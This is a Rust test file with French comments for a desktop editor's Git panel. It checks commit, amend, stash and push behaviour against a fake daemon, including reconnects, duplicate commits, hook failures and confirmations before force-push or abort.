/// Démon redémarré : ses révisions repartent de 1 ; le premier statut de la nouvelle connexion est
/// pris quand même.
#[gpui::test]
fn restart_accepts_lower_revision(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let mut old = set_status(&fake, vec![entry("old.rs", ".", "M")]);
    old.revision = 5;
    fake.statuses.lock().unwrap().insert("lab".into(), old);
    let o = opened(cx, &fake);
    assert_eq!(shown_paths(cx), ["old.rs"]);
    set_status(&fake, vec![entry("new.rs", ".", "M")]);
    reconnect(cx, &o.link);
    until(cx, "statut du nouveau démon", |cx| {
        shown_paths(cx) == ["new.rs"]
    });
}

/// Validation partie, connexion perdue avant son issue : « Valider » se libère, l'issue est dite
/// inconnue, le statut relu.
#[gpui::test]
fn lost_commit_is_released(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, vec![entry("a.rs", "M", ".")]);
    let o = opened(cx, &fake);
    let mut vcx = painted(cx, &o);
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    vcx.update(|window, cx| message.update(cx, |s, cx| s.set_value("Corrige x", window, cx)));
    let mut vcx = frame(cx, o.win.1);
    click(&mut vcx, "scm-commit");
    let committing = |cx: &mut TestAppContext| {
        cx.update(|cx| model_of("lab", cx).is_some_and(|m| m.read(cx).committing))
    };
    // Partie (`OperationStarted` reçu), son issue jamais venue.
    until(cx, "validation partie", |_| fake.asked("GitCommit") == 1);
    cx.run_until_parked();
    assert!(committing(cx));
    let reads = fake.asked("GitStatusGet");
    reconnect(cx, &o.link);
    until(cx, "statut relu", |_| fake.asked("GitStatusGet") > reads);
    assert!(!committing(cx), "« Valider » libéré");
    let error = cx.update(|cx| model_of("lab", cx).and_then(|m| m.read(cx).error.clone()));
    assert_eq!(error.as_deref(), Some("Résultat inconnu, statut rechargé"));
}

/// ⌘↩ deux fois avant que l'opération ne paraisse : une seule validation.
#[gpui::test]
fn double_secondary_enter_commits_once(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, vec![entry("a.rs", "M", ".")]);
    let o = opened(cx, &fake);
    let mut vcx = painted(cx, &o);
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    vcx.update(|window, cx| message.update(cx, |s, cx| s.set_value("Corrige x", window, cx)));
    fake.held.lock().unwrap().insert("GitCommit".into());
    let panel = o.panel.clone();
    vcx.update(|window, cx| {
        panel.update(cx, |p, cx| {
            p.commit(v1::GitThen::None, window, cx);
            p.commit(v1::GitThen::None, window, cx);
        })
    });
    until(cx, "validation envoyée", |_| fake.asked("GitCommit") >= 1);
    fake.held.lock().unwrap().clear();
    // Une relecture partie après les validations, revenue : toute validation envoyée est arrivée.
    let reads = fake.asked("GitStatusGet");
    cx.update(|cx| reread("lab", cx));
    until(cx, "relu", |_| fake.asked("GitStatusGet") > reads);
    assert_eq!(fake.asked("GitCommit"), 1);
}

/// L'issue d'une validation arrivée après « Résultat inconnu » ne vide pas le message tapé depuis ;
/// celle de la validation en cours, texte inchangé, le vide.
#[gpui::test]
fn late_commit_done_keeps_new_message(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, vec![entry("a.rs", "M", ".")]);
    let o = opened(cx, &fake);
    let message = o.panel.read_with(cx, |p, _| p.message.clone());
    let text = |cx: &mut TestAppContext| message.read_with(cx, |s, _| s.value().to_string());
    let type_in = |cx: &mut TestAppContext, typed: &str| {
        let mut vcx = painted(cx, &o);
        vcx.update(|window, cx| message.update(cx, |s, cx| s.focus(window, cx)));
        vcx.simulate_input(typed);
    };
    let commit = |cx: &mut TestAppContext, n: usize| {
        let mut vcx = frame(cx, o.win.1);
        click(&mut vcx, "scm-commit");
        until(cx, "validation partie", |_| fake.asked("GitCommit") == n);
        cx.run_until_parked();
    };
    type_in(cx, "Premier");
    commit(cx, 1);
    done(cx, &o.link, "op-1", None);
    let _ = frame(cx, o.win.1);
    assert_eq!(text(cx), "", "validation en cours, texte inchangé : vidé");
    type_in(cx, "Second");
    commit(cx, 2);
    reconnect(cx, &o.link);
    type_in(cx, " bis");
    done(cx, &o.link, "op-2", None);
    let _ = frame(cx, o.win.1);
    assert_eq!(text(cx), "Second bis");
}

/// « Modifier le dernier commit » coché : un texte tapé pendant la validation reste après sa
/// réussite ; un champ intact est remis, la case décochée.
#[gpui::test]
fn amend_commit_keeps_text_typed_in_flight(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let mut status = set_status(&fake, vec![entry("a.rs", "M", ".")]);
    status.head_message = "Ancien".into();
    fake.statuses.lock().unwrap().insert("lab".into(), status);
    let o = opened(cx, &fake);
    let message = o.panel.read_with(cx, |p, _| p.message.clone());
    let text = |cx: &mut TestAppContext| message.read_with(cx, |s, _| s.value().to_string());
    let amend = |cx: &mut TestAppContext| o.panel.read_with(cx, |p, _| p.amend);
    let check = |cx: &mut TestAppContext| {
        let mut vcx = painted(cx, &o);
        let panel = o.panel.clone();
        vcx.update(|window, cx| panel.update(cx, |p, cx| p.set_amend(true, window, cx)));
    };
    let type_in = |cx: &mut TestAppContext, typed: &str| {
        let mut vcx = painted(cx, &o);
        vcx.update(|window, cx| message.update(cx, |s, cx| s.focus(window, cx)));
        vcx.simulate_input(typed);
    };
    let commit = |cx: &mut TestAppContext, n: usize| {
        let mut vcx = frame(cx, o.win.1);
        click(&mut vcx, "scm-commit");
        until(cx, "validation partie", |_| fake.asked("GitCommit") == n);
        cx.run_until_parked();
    };
    // Un brouillon tapé avant de cocher : la validation intacte remet quand même le champ.
    type_in(cx, "wip");
    check(cx);
    assert_eq!(text(cx), "Ancien");
    commit(cx, 1);
    done(cx, &o.link, "op-1", None);
    let _ = frame(cx, o.win.1);
    assert!(!amend(cx), "case décochée");
    assert_eq!(text(cx), "");
    // Texte tapé pendant la validation : gardé.
    check(cx);
    commit(cx, 2);
    // Le message rechargé met le curseur à la fin : la frappe le continue.
    type_in(cx, " bis");
    done(cx, &o.link, "op-2", None);
    let _ = frame(cx, o.win.1);
    assert_eq!(text(cx), "Ancien bis");
}

/// Commandes « Git » (palette, menu) sur l'espace de la fenêtre : récupérer, remiser ; forcer et
/// abandonner confirmés « sans annulation » ; valider sans message donne le focus au message ;
/// barre fermée, la commande l'ouvre (son retour s'y lit).
#[gpui::test]
fn git_commands_act_on_window_space(cx: &mut TestAppContext) {
    use crate::commands::{GitAbort, GitCommit, GitFetch, GitForcePush, GitStash};
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let o = opened(cx, &fake);
    toggle(cx, &o.win);
    let open = |cx: &mut TestAppContext| right(cx, &o.win).read_with(cx, |b, _| b.open);
    assert!(!open(cx));
    let mut vcx = painted(cx, &o);
    vcx.dispatch_action(GitFetch);
    let fetch = v1::GitRemoteKind::Fetch as i32;
    until(cx, "récupéré", |_| remote_ops(&fake) == [(fetch, false)]);
    assert!(open(cx), "la barre s'ouvre sur Modifications");

    let mut vcx = painted(cx, &o);
    vcx.dispatch_action(GitStash);
    let stash = v1::GitRefKind::StashPush as i32;
    let ref_ops = |fake: &Fake| {
        fake.sent(|m| match m {
            Method::GitRefOp(r) => Some(r.kind),
            _ => None,
        })
    };
    until(cx, "remisé", |_| ref_ops(&fake) == [stash]);

    for (action, title) in [
        (
            Box::new(GitForcePush) as Box<dyn gpui::Action>,
            "Forcer la poussée de main ?",
        ),
        (Box::new(GitAbort), "Abandonner l'opération en cours ?"),
    ] {
        CONFIRMS.with(|c| c.borrow_mut().clear());
        let mut vcx = painted(cx, &o);
        vcx.update(|window, cx| window.dispatch_action(action.boxed_clone(), cx));
        vcx.run_until_parked();
        let (shown, text) = confirms().pop().expect(title);
        assert_eq!(shown, title);
        assert!(text.ends_with("sans annulation"), "{text}");
        vcx.update(|window, cx| window.close_dialog(cx));
    }
    assert_eq!(
        remote_ops(&fake).len(),
        1,
        "rien de forcé sans confirmation"
    );
    assert_eq!(
        ref_ops(&fake),
        [stash],
        "rien d'abandonné sans confirmation"
    );

    let mut vcx = painted(cx, &o);
    vcx.dispatch_action(GitCommit);
    vcx.run_until_parked();
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    let focused = vcx.update(|window, cx| {
        gpui::Focusable::focus_handle(message.read(cx), cx).is_focused(window)
    });
    assert!(focused, "message vide : le champ prend le focus");
    assert_eq!(fake.asked("GitCommit"), 0);

    // Message écrit, barre ouverte sur l'espace : la commande valide (le panneau lit la coquille,
    // hors de sa mise à jour).
    let mut vcx = painted(cx, &o);
    vcx.simulate_input("Premier");
    vcx.dispatch_action(GitCommit);
    until(cx, "validé", |_| fake.asked("GitCommit") == 1);
    // Modifier : la case cochée, rien d'envoyé.
    let mut vcx = painted(cx, &o);
    vcx.dispatch_action(crate::commands::GitAmend);
    vcx.run_until_parked();
    assert!(o.panel.read_with(&vcx, |p, _| p.amend), "case cochée");
    assert_eq!(fake.asked("GitCommit"), 1);
}

/// Brouillon dans `lab`, barre fermée, fenêtre passée sur `api` : « Valider et pousser » ne valide
/// rien (ni le brouillon de `lab` dans `api`) ; la barre s'ouvre, le message d'`api` a le focus.
#[gpui::test]
fn commit_command_never_commits_another_space_draft(cx: &mut TestAppContext) {
    use crate::commands::GitCommitAndPush;
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let mut api = set_status(&fake, Vec::new());
    api.workspace_id = "api".into();
    fake.statuses.lock().unwrap().insert("api".into(), api);
    let o = opened(cx, &fake);
    let mut vcx = painted(cx, &o);
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    vcx.update(|window, cx| message.update(cx, |s, cx| s.focus(window, cx)));
    vcx.run_until_parked();
    vcx.simulate_input("Brouillon de lab");
    toggle(cx, &o.win);
    show(cx, &o.win, "api");
    let mut vcx = painted(cx, &o);
    vcx.dispatch_action(GitCommitAndPush);
    vcx.run_until_parked();
    let mut vcx = painted(cx, &o);
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(fake.asked("GitCommit"), 0, "rien de validé");
    assert!(
        right(cx, &o.win).read_with(cx, |b, _| b.open),
        "barre ouverte"
    );
    let focused = vcx.update(|window, cx| {
        gpui::Focusable::focus_handle(message.read(cx), cx).is_focused(window)
    });
    assert!(focused, "le message a le focus");
    let text = message.read_with(&vcx, |s, _| s.value().to_string());
    assert_ne!(text, "Brouillon de lab", "le brouillon de lab ne suit pas");
}

/// Brouillon d'`api` écrit barre ouverte ; passage sur `lab`, barre fermée, retour sur `api` :
/// « Valider et pousser » ne valide pas ce texte, que la barre fermée cachait (constat de sécurité,
/// `seen` de `run`) ; la barre s'ouvre, le message a le focus.
#[gpui::test]
fn commit_command_ignores_a_draft_not_on_screen(cx: &mut TestAppContext) {
    use crate::commands::GitCommitAndPush;
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let mut api = set_status(&fake, Vec::new());
    api.workspace_id = "api".into();
    fake.statuses.lock().unwrap().insert("api".into(), api);
    let o = opened(cx, &fake);
    show(cx, &o.win, "api");
    until(cx, "statut d'api lu", |cx| {
        cx.update(|cx| model_of("api", cx).is_some_and(|m| m.read(cx).status.is_some()))
    });
    let mut vcx = painted(cx, &o);
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    vcx.update(|window, cx| message.update(cx, |s, cx| s.focus(window, cx)));
    vcx.run_until_parked();
    vcx.simulate_input("Brouillon d'api");
    show(cx, &o.win, "lab");
    painted(cx, &o);
    toggle(cx, &o.win);
    show(cx, &o.win, "api");
    let mut vcx = painted(cx, &o);
    vcx.dispatch_action(GitCommitAndPush);
    vcx.run_until_parked();
    let mut vcx = painted(cx, &o);
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(
        message.read_with(&vcx, |s, _| s.value().to_string()),
        "Brouillon d'api",
        "le brouillon revient"
    );
    assert_eq!(fake.asked("GitCommit"), 0, "rien de validé");
    assert!(
        right(cx, &o.win).read_with(cx, |b, _| b.open),
        "barre ouverte"
    );
    let focused = vcx.update(|window, cx| {
        gpui::Focusable::focus_handle(message.read(cx), cx).is_focused(window)
    });
    assert!(focused, "le message a le focus");
}

/// `ScPanel::commit` sur un panneau resté sur `lab` (barre fermée, rien de peint) quand la fenêtre
/// montre `api` : refusé, le brouillon de lab ne part pas dans api.
#[gpui::test]
fn panel_commit_refuses_a_lagging_space(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let o = opened(cx, &fake);
    let mut vcx = painted(cx, &o);
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    vcx.update(|window, cx| message.update(cx, |s, cx| s.focus(window, cx)));
    vcx.run_until_parked();
    vcx.simulate_input("Brouillon de lab");
    toggle(cx, &o.win);
    show(cx, &o.win, "api");
    let mut vcx = painted(cx, &o);
    vcx.update(|window, cx| {
        o.panel
            .update(cx, |p, cx| p.commit(v1::GitThen::Push, window, cx))
    });
    vcx.run_until_parked();
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(fake.asked("GitCommit"), 0);
}

/// « Valider et pousser », le commit fait et la poussée refusée (non-avance-rapide) : traité comme un
/// commit réussi (message vidé, toast « Annuler ») suivi d'une poussée refusée (« Tirer puis
/// pousser »).
#[gpui::test]
fn commit_ok_then_push_rejected(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let mut status = set_status(&fake, vec![entry("a.rs", "M", ".")]);
    status.head = "a".repeat(40);
    fake.statuses
        .lock()
        .unwrap()
        .insert("lab".into(), status.clone());
    let o = opened(cx, &fake);
    let mut vcx = painted(cx, &o);
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    vcx.update(|window, cx| message.update(cx, |s, cx| s.set_value("Corrige x", window, cx)));
    let panel = o.panel.clone();
    vcx.update(|window, cx| panel.update(cx, |p, cx| p.commit(v1::GitThen::Push, window, cx)));
    until(cx, "validation envoyée", |_| fake.asked("GitCommit") == 1);
    status.head = "b".repeat(40);
    status.entries.clear();
    fake.statuses.lock().unwrap().insert("lab".into(), status);
    fake.reply(
        "GitUndo",
        response::Result::UndoPlan(v1::UndoPlan {
            label: "Commit « Corrige x\u{200b} »".into(),
            ..Default::default()
        }),
    );
    let rejected = v1::Error {
        code: "rejected_non_fast_forward".into(),
        message: "fetch first".into(),
    };
    committed_then_failed(cx, &o.link, "op-1", rejected);
    until(cx, "tirer puis pousser", |_| {
        toasts().iter().any(|t| t.ends_with("[Tirer puis pousser]"))
    });
    until(cx, "annuler", |_| {
        toasts().contains(&"Annuler : Commit « Corrige x\\u{200b} »".to_owned())
    });
    let m = cx.update(|cx| model_of("lab", cx)).unwrap();
    let (committing, committed, error) =
        m.read_with(cx, |m, _| (m.committing, m.committed, m.error.clone()));
    assert!(!committing);
    assert_eq!(committed, 1, "message remis");
    assert_eq!(error, None, "pas un échec du commit");
}

/// Un crochet refuse le commit : un échec du commit, message gardé, même si HEAD a bougé entre-temps
/// (commit du terminal pas encore vu par le panneau) : seul le démon dit si le commit est fait.
#[gpui::test]
fn commit_and_push_refused_by_hook_stays_a_commit_failure(cx: &mut TestAppContext) {
    let fake = git_fake(cx);
    let mut status = set_status(&fake, vec![entry("a.rs", "M", ".")]);
    status.head = "a".repeat(40);
    fake.statuses
        .lock()
        .unwrap()
        .insert("lab".into(), status.clone());
    let o = opened(cx, &fake);
    let mut vcx = painted(cx, &o);
    let message = o.panel.read_with(&vcx, |p, _| p.message.clone());
    vcx.update(|window, cx| message.update(cx, |s, cx| s.set_value("Corrige x", window, cx)));
    let panel = o.panel.clone();
    vcx.update(|window, cx| panel.update(cx, |p, cx| p.commit(v1::GitThen::Push, window, cx)));
    until(cx, "validation envoyée", |_| fake.asked("GitCommit") == 1);
    // Un commit fait au terminal pendant ce temps.
    status.head = "c".repeat(40);
    fake.statuses.lock().unwrap().insert("lab".into(), status);
    let hook = v1::Error {
        code: "hook_failed".into(),
        message: "lint".into(),
    };
    done(cx, &o.link, "op-1", Some(hook));
    let m = cx.update(|cx| model_of("lab", cx)).unwrap();
    until(cx, "erreur", |cx| m.read_with(cx, |m, _| m.error.is_some()));
    crate::daemon_link::tests::barrier(cx, &fake.conn);
    assert_eq!(m.read_with(cx, |m, _| m.committed), 0, "message gardé");
    assert!(
        m.read_with(cx, |m, _| m.error.clone())
            .unwrap()
            .contains("crochet")
    );
    assert!(!toasts().iter().any(|t| t.starts_with("Annuler :")));
}

/// « Restaurer le dernier stash » sans stash (statut lu, `stashes == 0`) : refusé, aucun `GitRefOp` ;
/// avec un stash : envoyé.
#[gpui::test]
fn stash_pop_refused_without_stash(cx: &mut TestAppContext) {
    use crate::commands::GitStashPop;
    let fake = git_fake(cx);
    set_status(&fake, Vec::new());
    let o = opened(cx, &fake);
    let pops = |fake: &Fake| {
        fake.sent(|m| match m {
            Method::GitRefOp(r) if r.kind == v1::GitRefKind::StashPop as i32 => Some(()),
            _ => None,
        })
        .len()
    };
    let mut vcx = painted(cx, &o);
    vcx.dispatch_action(GitStashPop);
    vcx.run_until_parked();
    assert_eq!(toasts(), [NO_STASH]);
    assert_eq!(pops(&fake), 0);
    let mut status = set_status(&fake, Vec::new());
    status.stashes = 1;
    fake.statuses.lock().unwrap().insert("lab".into(), status);
    cx.update(|cx| reread("lab", cx));
    until(cx, "statut relu", |cx| {
        cx.update(|cx| stash_count("lab", cx) == Some(1))
    });
    let mut vcx = painted(cx, &o);
    vcx.dispatch_action(GitStashPop);
    until(cx, "restauré", |_| pops(&fake) == 1);
}
